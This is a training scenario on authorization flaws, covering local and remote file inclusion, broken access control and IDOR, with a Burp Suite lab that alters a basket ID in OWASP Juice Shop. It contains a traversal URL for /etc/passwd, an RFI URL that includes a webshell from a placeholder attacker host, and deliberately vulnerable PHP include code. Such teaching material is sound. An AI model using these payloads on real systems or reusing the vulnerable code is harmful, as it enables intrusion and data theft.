## INTRODUCTION

Authorization logic errors remain a top critical security risk, allowing attackers to bypass restrictions and access sensitive data or administrative functions. In this scenario, you will utilize Burp Suite on Ubuntu to analyze and exploit these vulnerabilities within a Dockerized Juice Shop environment. By mastering Directory Traversal, Local and Remote File Inclusion (LFI/RFI), and Insecure Direct Object References (IDOR), you will enhance your ability to identify and remediate broken access controls in complex web applications.

## LAB ACCESS GUIDELINES

To support the completion of this scenario, you are provided with an Ubuntu VM.

Browser-based access is provided via the web service for GUI.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Ubuntu|192.168.125.24|ubuntu|password|

Run the following command to start the target application:

```
sudo docker run -d -p 3000:3000 bkimminich/juice-shop
```

Access it on the browser via `localhost:3000`

For VPN access steps, see the Rules section.

With the environment ready, we will examine the first vulnerability class: Local File Inclusion.

## LOCAL FILE INCLUSION (LFI)

Web servers control access to privileged files and resources through configuration settings. Privileged files include files that should only be accessible by system administrators. Files like `/etc/passwd`.

LFI attacks are an attempt to access privileged files using directory traversal attacks. Some of these attacks include different styles like:

- Dot-dot-slash attack
    
- Directory brute forcing
    
- Directory climbing
    
- Backtracking
    

### How do they work?

When an application accepts a file path as input, the app treats that input as safe. One can therefore inject a local file that exists in the server and cause the server to return it. A hacker can also make a request that executes a malicious PHP script if the server provides the ability to upload files.

_[Graphic Prompt: A minimalist schematic diagram on a solid dark background. Show a hierarchical file system tree structure with thin lines. The tree should have a "Web Root" folder at the bottom containing "contact.php" and a "System Root" folder at the top containing "passwd". Draw a curved directional arrow path starting from the web root, moving up three levels using "../" text labels next to the steps, and landing on the "passwd" file.]_

Take an example of an application that includes the name of a file in the URL:

```
https://example.com/?page=contact.php
```

An attacker can change the URL to look like this:

```
https://example.com/?page=../../../../../../etc/passwd
```

If the application does not filter the file being called, and the vulnerability exists, the `/etc/passwd` file will be returned

```
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
```

The PHP code below allows reading the content of arbitrary files in the servers

```
<?php include($_GET[‘file’].”.php”); ?>
```

### Impact

Impact can vary based on the exploitation and the read permissions of the web server user. Based on this, an attacker can gather sensitive information such as `/etc/passwd` file, harvest useful information from log files, or combine this vulnerability with other attack vectors to execute commands remotely.

> |   |   |
> |---|---|
> ||**Reflection Point: Traversal Logic**|
> 
> Why does the character sequence `../` allow an attacker to escape the web root directory?
> 
> _Model Answer: The dot-dot-slash sequence is a standard navigational command in file systems that tells the operating system to move to the parent directory. By chaining them, an attacker can navigate up to the root of the file system._

### Remediation

> |   |   |
> |---|---|
> ||**Key Point: Remediation Strategy**|
> 
> The most effective remediation is to avoid passing user-submitted input to a file system or framework. One can also maintain a whitelist for files that can be loaded from a server. Requests containing invalid parameters can be rejected, reducing the attack surface for malicious users to manipulate the path.

While LFI exploits local resources, attackers may also attempt to force the server to load external scripts.

## REMOTE FILE INCLUSION (RFI)

LFI is similar to RFI in that it involves uploading malicious files to servers via web browsers. The difference will come in where, unlike RFI, LFI aims to exploit insecure file upload functions that fail to validate user-supplied/controlled input.

Remote File Inclusion is an attack targeting vulnerabilities in web applications that dynamically reference external scripts. The goal is to exploit the referencing function in order to upload malware e.g. **backdoor shells** from a remote URL located within a different domain.

> |   |   |
> |---|---|
> ||**Easy to Confuse: LFI vs RFI**|

**LFI (Local File Inclusion):** The attacker includes a file that is already present on the target server's file system (e.g., `/etc/passwd`).  
**RFI (Remote File Inclusion):** The attacker forces the server to fetch and include a file from an external URL (e.g., `http://attacker.com/evil.php`).

### How they work

Consider the un-sanitized code below:

```
$incfile = $_REQUEST["file"];
include($incfile.".php");
```

Using the above, an attacker can make an HTTP request to trick the application into executing server-side malicious code, e.g a backdoor or a webshell

```
http://example.com/?file=http://attacker.example.com/shell.php
```

_[Graphic Prompt: A flat, minimalist network diagram on a solid dark background. On the left, a server icon labeled "Victim Web Server". On the right, a server icon labeled "Attacker Server". Connect them with a single thin line representing a request. Above the line, place a small white label "include(http://.../shell.php)". Inside the Attacker Server, show a simple script file icon.]_

In this example, the malicious file is included and runs with the execution permissions of the server user who runs the web application. That allows an attacker to run any code they want on the web server.

> |   |   |
> |---|---|
> ||**Watch out for this: PHP Configuration**|
> 
> RFI attacks often fail on modern servers because the `allow_url_include` directive is set to **off** by default in `php.ini`. You must verify this setting if you are testing for RFI vulnerabilities.

### Impact

The consequence of a successful RFI includes information theft, complete site takeover, RCE e.t.c

### Remediation

> |   |   |
> |---|---|
> ||**Key Point: RFI Prevention**|
> 
> The best way to prevent RFI is to never include files based on user input. If this is impossible, the application should maintain a whitelist of files that can be included. In PHP, most current installations are configured with **allow_url_include** set to **off** in **php.ini,** This makes it impossible for malicious users to include remote files.

Beyond file inclusion, flawed logic in user permissions can lead to broader access control failures.

## BROKEN ACCESS CONTROL

Privilege is a term that refers to what a user is permitted to do. Common privileges include viewing and editing files, modifying system files, etc.

Privilege escalation is when a user receives privileges that they are not supposed to have. These privileges can be used to delete files, view private data, or install malicious files. This occurs when a system has a bug that allows authorization checks to be bypassed.

There are 2 types of privilege escalation:

1. **Vertical** - this is where a low privileged user or an application accesses functionality or content reserved for higher privilege users or applications.
    
2. **Horizontal** - this is where a normal user accesses functions or content reserved for other normal users.
    

> |   |   |
> |---|---|
> ||**Easy to Confuse: Escalation Types**|
> 
> **Vertical Escalation:** Moving _up_ the hierarchy (e.g., User to Admin).  
> **Horizontal Escalation:** Moving _sideways_ within the same level (e.g., User A accessing User B's data). This is often achieved via IDOR.

_[Graphic Prompt: A split-screen comparison diagram on a solid dark background. Left side labeled "Vertical Escalation": Show a pyramid hierarchy with "Admin" at the top and "User" at the bottom. A bold arrow points upward from User to Admin. Right side labeled "Horizontal Escalation": Show two identical user icons side-by-side on the same level, labeled "User A" and "User B". A bold arrow points sideways from User A to User B.]_

### How they work

In the example below, the application uses unverified data in an SQL statement that is accessing account information

```
pstmt.setString(1, request.getParameter("account"));
ResultSet results = pstmt.executeQuery();
```

The account parameter in the browser can simply be modified to send whatever account number you want. If not properly verified, the attacker can access any user’s account.

```
http://example.com/app/accountInfo?acct=notmyacct
```

In this other example below, an attacker can access different directories that they are not intended to do so

```
http://example.com/app/getappInfo
http://example.com/app/admin_getappInfo
```

> |   |   |
> |---|---|
> ||**Reflection Point: Client vs Server**|
> 
> Why is it insufficient to simply hide an administration button on the front-end interface as a security measure?

_Model Answer: Hiding a button only changes the UI. It does not prevent an attacker from manually crafting a request to the backend API endpoint (e.g., /admin) if the server fails to verify the user's permissions._

### Impact

This vulnerability may lead to access to sensitive information.

### Remediation

> |   |   |
> |---|---|
> ||**Key Point: Trusted Enforcement**|
> 
> Access control is only effective if enforced in trusted server-side code or server-less API, where the attacker cannot modify the access control check or metadata.  
> • Deny access to functionality by default.  
> • Use Access control lists and role-based authentication mechanisms.

A specific and prevalent manifestation of broken access control is the Insecure Direct Object Reference (IDOR).

## INDIRECT OBJECT REFERENCE (IDOR)

IDOR is a type of access control vulnerability that arises when an application uses user-supplied input to access objects directly. These vulnerabilities are commonly associated with horizontal privilege escalation, but can also arise in cases of vertical privilege escalation.

### How they work

An IDOR flaw occurs when a server fails to validate incoming HTTP requests to access objects. If an application cannot determine the authenticity of the user trying to access an object, it reveals an object’s details to attackers.

It arises as a consequence of the following:

- Users can alter user-supplied input such as a URL parameter value or form data to modify an object reference
    
- A web server could expose a direct reference to an internal operation or object
    
- A web application lacking sufficient authorization checks for access to internal objects.
    

### Impact

- Unauthorized access to sensitive data
    
- Object manipulation, which could further escalate privileges
    
- Direct file access
    

### Remediation

> |   |   |
> |---|---|
> ||**Key Point: Remediation Controls**|
> 
> Servers should implement authorization and access controls to ensure the request belongs to a user with permission to access the object.  
> Reference direct objects using alternate IDs like GUID. This mapping technique refrains an application from exposing internal object identifiers since it acts as an intermediary between client input data and server-side processed data.  
> Performing regular tests either manually or automatically to identify gaps in server validation and access controls

> |   |   |
> |---|---|
> ||**Reflection Point: GUID Usage**|
> 
> What would happen if the application used a GUID (e.g., `550e8400-e29b...`) instead of a simple integer like `6`?

_Model Answer: Using a GUID makes the object identifier computationally infeasible to guess, preventing attackers from simply iterating through numbers to access other users' data._

We will see an example of how we can exploit an authorization vulnerability below

## LAB

In this lab, you will see how you can access another user's information via a broken access control vulnerability. Details to access the lab are included in the rules section.

Begin by creating a test user by registering via this URL `http://localhost:3000/#/register` and then logging into the application.

![](https://cdn.cyberranges.com/public/user/62978294f9faf40008aa2b2f/dda29957_auth1.png)

You will be presented with the dashboard below.

![](https://cdn.cyberranges.com/public/user/62978294f9faf40008aa2b2f/5a9a530a_auth.png)

We can add some items to our basket and view the requests in Burp Suite. Click on "Your Basket" to view the items you have added to the basket.

![](https://cdn.cyberranges.com/public/user/62978294f9faf40008aa2b2f/0d60e38d_auth13.png)

Set up foxyproxy extension to proxy the request via Burp. Reload the "Your Basket" page and the request information will show up in the proxy intercept tab.

> |   |   |
> |---|---|
> ||**Watch out for this: Intercept Controls**|
> 
> When forwarding requests in Burp, click "Forward" one by one. If you forward too quickly or turn off the interceptor, you might miss the specific basket request required for the exploit.

You will have to click "forward" multiple times to forward the requests' information that we don't need.

![](https://cdn.cyberranges.com/public/user/62978294f9faf40008aa2b2f/762d6dcf_auth3.png)

While forwarding the requests, you will reach a request that resembles the one below.

![](https://cdn.cyberranges.com/public/user/62978294f9faf40008aa2b2f/b7a738b6_auth2.png)

As you can see, we are querying an endpoint that responds with information regarding the user querying it. A parameter value, (6), possibly refers to information belonging to a user with ID 6.

So, what if we changed it to 1, could we access another user's basket information?

Change the (6) to a (1) as shown below

![](https://cdn.cyberranges.com/public/user/62978294f9faf40008aa2b2f/61c49a2d_auth4.png)

Click on forward, and you will realize that the new basket information belongs to another user, and we have successfully exploited a Broken Access Control (IDOR) vulnerability. The new basket information is as shown below:

![](https://cdn.cyberranges.com/public/user/62978294f9faf40008aa2b2f/ff0d865b_auth5.png)

**NOTE:** Ensure you restore the FoxyProxy settings to default after completing the lab to regain normal internet access.

## CONCLUSION

Having covered a simple authorization vulnerability, we have come to the end of this scenario.

## METADATA

This scenario provides a comprehensive practical guide to identifying and exploiting Broken Access Control vulnerabilities. The learner actively engages with the OWASP Juice Shop environment to perform LFI and IDOR attacks. Author: Trevor Saudi.